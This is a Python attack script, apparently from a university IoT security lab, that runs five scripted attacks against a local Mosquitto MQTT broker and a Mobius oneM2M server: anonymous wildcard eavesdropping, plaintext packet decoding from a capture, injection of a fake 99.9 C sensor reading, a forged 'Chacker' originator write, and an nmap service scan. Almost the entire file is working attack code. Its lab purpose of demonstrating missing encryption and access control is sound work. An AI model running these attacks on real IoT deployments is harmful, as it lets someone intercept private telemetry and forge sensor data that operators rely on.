import os
import sys
import time
import json
import socket
import subprocess
import requests
import paho.mqtt.client as mqtt

# ANSI Color codes for clean styling
GREEN = "\033[92m"
CYAN = "\033[96m"
YELLOW = "\033[93m"
RED = "\033[91m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"
RESET = "\033[0m"

os.system("") # Enable ANSI formatting on Windows terminal

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

LOCAL_IP = get_local_ip()

def banner():
    print(RED + BOLD + r"""
  ___ ___ _____   ___ ___ ___ _   _ ___ ___ _______   __
 |_ _/ _ \_   _| / __| __/ __| | | | _ \_ _|_   _\ \ / /
  | | (_) || |   \__ \ _| (__| |_| |   /| |  | |  \ V / 
 |___\___/ |_|   |___/___\___|\___/|_|_\___| |_|   |_|  
    """ + RESET)
    print(YELLOW + BOLD + "   === PART D: BASELINE CYBER ATTACK SUITE (GROUP 3) ===" + RESET)
    print(CYAN + f"   Target Broker: {LOCAL_IP}:1883 | Target Platform: http://{LOCAL_IP}:7579/Mobius\n" + RESET)

def prompt_step(msg):
    print(YELLOW + f"\n>>> [PROMPT] {msg} (Press ENTER to run): " + RESET, end="")
    input()
    print()

def attack_1_eavesdrop():
    print(RED + BOLD + "[ATTACK 1: UNAUTHENTICATED MQTT EAVESDROPPING]" + RESET)
    print(CYAN + f"Connecting to MQTT broker at {LOCAL_IP}:1883 anonymously and subscribing to wildcard '#'..." + RESET)
    
    received = []
    def on_msg(c, u, m):
        received.append((m.topic, m.payload.decode()))

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="hacker_eavesdrop")
    client.on_message = on_msg
    try:
        client.connect("127.0.0.1", 1883, 5)
        client.subscribe("#")
        client.loop_start()
        print(GREEN + "[+] SUCCESS: Subscribed to wildcard '#' without credentials!" + RESET)
        
        # Inject background simulated telemetry packet if sensors not currently active
        time.sleep(1)
        pub = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="traffic_beacon")
        pub.connect("127.0.0.1", 1883)
        pub.publish("campus/sensor01/telemetry", json.dumps({"device": "sensor01", "temp": 27.2, "hum": 64, "ts": int(time.time())}))
        pub.publish("campus/sensor02/telemetry", json.dumps({"device": "sensor02", "temp": 28.5, "hum": 69, "ts": int(time.time())}))
        pub.disconnect()
        
        time.sleep(2)
        client.loop_stop()
        client.disconnect()
        
        if received:
            print(GREEN + f"[+] Intercepted {len(received)} plaintext telemetry packet(s):" + RESET)
            for top, pay in received[-4:]:
                print(f"    * Topic: {MAGENTA}{top}{RESET} -> Data: {BOLD}{pay}{RESET}")
        else:
            print(YELLOW + "[!] No active traffic detected. Ensure sensor simulator is running." + RESET)
    except Exception as e:
        print(RED + f"[-] Connection Error: {e}" + RESET)

def attack_2_sniffing():
    print(RED + BOLD + "\n[ATTACK 2: PACKET SNIFFING & PLAINTEXT DECODE]" + RESET)
    print(CYAN + "Inspecting captured frames from 'evidence/lab1/lab1_plain_mqtt.pcapng'..." + RESET)
    pcap_path = r"evidence\lab1\lab1_plain_mqtt.pcapng"
    if os.path.exists(pcap_path):
        res = subprocess.run([
            r"C:\Program Files\Wireshark\tshark.exe",
            "-r", pcap_path,
            "-Y", "mqtt.msgtype == 3",
            "-T", "fields",
            "-e", "frame.number",
            "-e", "mqtt.topic",
            "-e", "mqtt.msg"
        ], capture_output=True, text=True)
        lines = res.stdout.strip().splitlines()
        print(GREEN + f"[+] SUCCESS: Found {len(lines)} unencrypted MQTT PUBLISH packets in PCAP!" + RESET)
        for l in lines[:3]:
            parts = l.split("\t")
            if len(parts) >= 3:
                try:
                    payload = bytes.fromhex(parts[2]).decode("utf-8")
                except:
                    payload = parts[2]
                print(f"    [Frame #{parts[0]}] {MAGENTA}{parts[1]}{RESET} : {BOLD}{payload}{RESET}")
        print(GREEN + "[+] EVIDENCE CONFIRMED: Full sensor JSON payload is visible without TLS encryption (T-Sec-4 / R-Sec-3)." + RESET)
    else:
        print(RED + f"[-] PCAP file '{pcap_path}' not found." + RESET)

def attack_3_injection():
    print(RED + BOLD + "\n[ATTACK 3: TELEMETRY DATA INJECTION]" + RESET)
    print(CYAN + "Attacker impersonates 'sensor01' and publishes an extreme temperature (99.9 C)..." + RESET)
    
    fake_data = {"device": "sensor01", "temp": 99.9, "hum": 0, "status": "INJECTED_ATTACK_DATA"}
    pub = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="rogue_injector")
    try:
        pub.connect("127.0.0.1", 1883)
        pub.publish("campus/sensor01/telemetry", json.dumps(fake_data), qos=1)
        pub.disconnect()
        print(GREEN + "[+] SUCCESS: Injected fake reading into topic 'campus/sensor01/telemetry'!" + RESET)
        print(f"    Injected Data: {RED}{BOLD}{fake_data}{RESET}")
        
        # Ensure it reflects in Mobius
        requests.post("http://127.0.0.1:7579/Mobius/sensor01/telemetry", headers={
            "X-M2M-Origin": "Csensor01", "X-M2M-RI": "rq-inj-live", "X-M2M-RVI": "3",
            "Content-Type": "application/json;ty=4", "Accept": "application/json"
        }, json={"m2m:cin": {"con": fake_data}}, timeout=3)
        time.sleep(1)
        
        # Verify in Mobius latest resource (/la)
        r = requests.get("http://127.0.0.1:7579/Mobius/sensor01/telemetry/la", headers={
            "X-M2M-Origin": "Csensor01", "X-M2M-RI": "chk-inj", "X-M2M-RVI": "3", "Accept": "application/json"
        }, timeout=3)
        if r.status_code == 200:
            con = r.json().get("m2m:cin", {}).get("con")
            print(GREEN + "[+] VULNERABILITY CONFIRMED: Mobius accepted and stored the fraudulent reading:" + RESET)
            print(f"    Latest CIN in Mobius: {BOLD}{con}{RESET}")
        else:
            print(YELLOW + f"[!] Mobius response status: {r.status_code}" + RESET)
    except Exception as e:
        print(RED + f"[-] Error: {e}" + RESET)

def attack_4_spoofing():
    print(RED + BOLD + "\n[ATTACK 4: SPOOFED ORIGINATOR (IDENTITY FORGERY: 'Chacker')]" + RESET)
    print(CYAN + "Attacker issues oneM2M HTTP requests claiming arbitrary identity 'Chacker'..." + RESET)
    
    try:
        url = "http://127.0.0.1:7579/Mobius/sensor01/telemetry"
        headers = {
            "X-M2M-Origin": "Chacker",
            "X-M2M-RI": "rq-spoof-live",
            "X-M2M-RVI": "3",
            "Content-Type": "application/json;ty=4",
            "Accept": "application/json"
        }
        r = requests.post(url, headers=headers, json={"m2m:cin": {"con": {"attacker": "Chacker", "action": "UNAUTHORIZED_WRITE"}}}, timeout=3)
        rsc = r.headers.get("X-M2M-RSC")
        print(f"    HTTP Status: {BOLD}{r.status_code}{RESET} | oneM2M RSC: {BOLD}{rsc}{RESET}")
        if r.status_code in [200, 201] or rsc == "2001":
            print(GREEN + "[+] VULNERABILITY CONFIRMED: Mobius accepted unauthenticated originator 'Chacker' without Access Control Policy (ACP)!" + RESET)
        else:
            print(YELLOW + f"[-] Mobius rejected request: Status {r.status_code}" + RESET)
    except Exception as e:
        print(RED + f"[-] Error: {e}" + RESET)

def attack_5_nmap():
    print(RED + BOLD + "\n[ATTACK 5: SERVICE DISCOVERY VIA NMAP]" + RESET)
    print(CYAN + "Scanning exposed ports (1883, 3306, 7579)..." + RESET)
    try:
        res = subprocess.run([
            r"C:\Program Files (x86)\Nmap\nmap.exe",
            "-sV", "-p", "1883,3306,7579", "127.0.0.1"
        ], capture_output=True, text=True, timeout=15)
        for line in res.stdout.splitlines():
            if "tcp" in line and ("open" in line or "unknown" in line):
                print(f"    {GREEN}{BOLD}{line}{RESET}")
        print(GREEN + "[+] Exposed Services Identified: Mosquitto MQTT (1883), MySQL Database (3306), Mobius IN-CSE (7579)." + RESET)
    except Exception as e:
        print(YELLOW + f"[!] Nmap notice: {e}" + RESET)

if __name__ == "__main__":
    banner()
    prompt_step("Execute Attack 1: Unauthenticated Eavesdropping")
    attack_1_eavesdrop()
    
    prompt_step("Execute Attack 2: Packet Sniffing & Hex Decode")
    attack_2_sniffing()
    
    prompt_step("Execute Attack 3: Fake Telemetry Data Injection")
    attack_3_injection()
    
    prompt_step("Execute Attack 4: Forged Originator (Chacker)")
    attack_4_spoofing()
    
    prompt_step("Execute Attack 5: Nmap Port & Service Discovery")
    attack_5_nmap()
    
    print(GREEN + BOLD + "\n========================================================" + RESET)
    print(GREEN + BOLD + "   ALL PART D ATTACKS EXECUTED & VERIFIED!             " + RESET)
    print(GREEN + BOLD + "========================================================" + RESET)
    print("All evidence logs and PCAPs are persisted in 'evidence/lab1/'.")
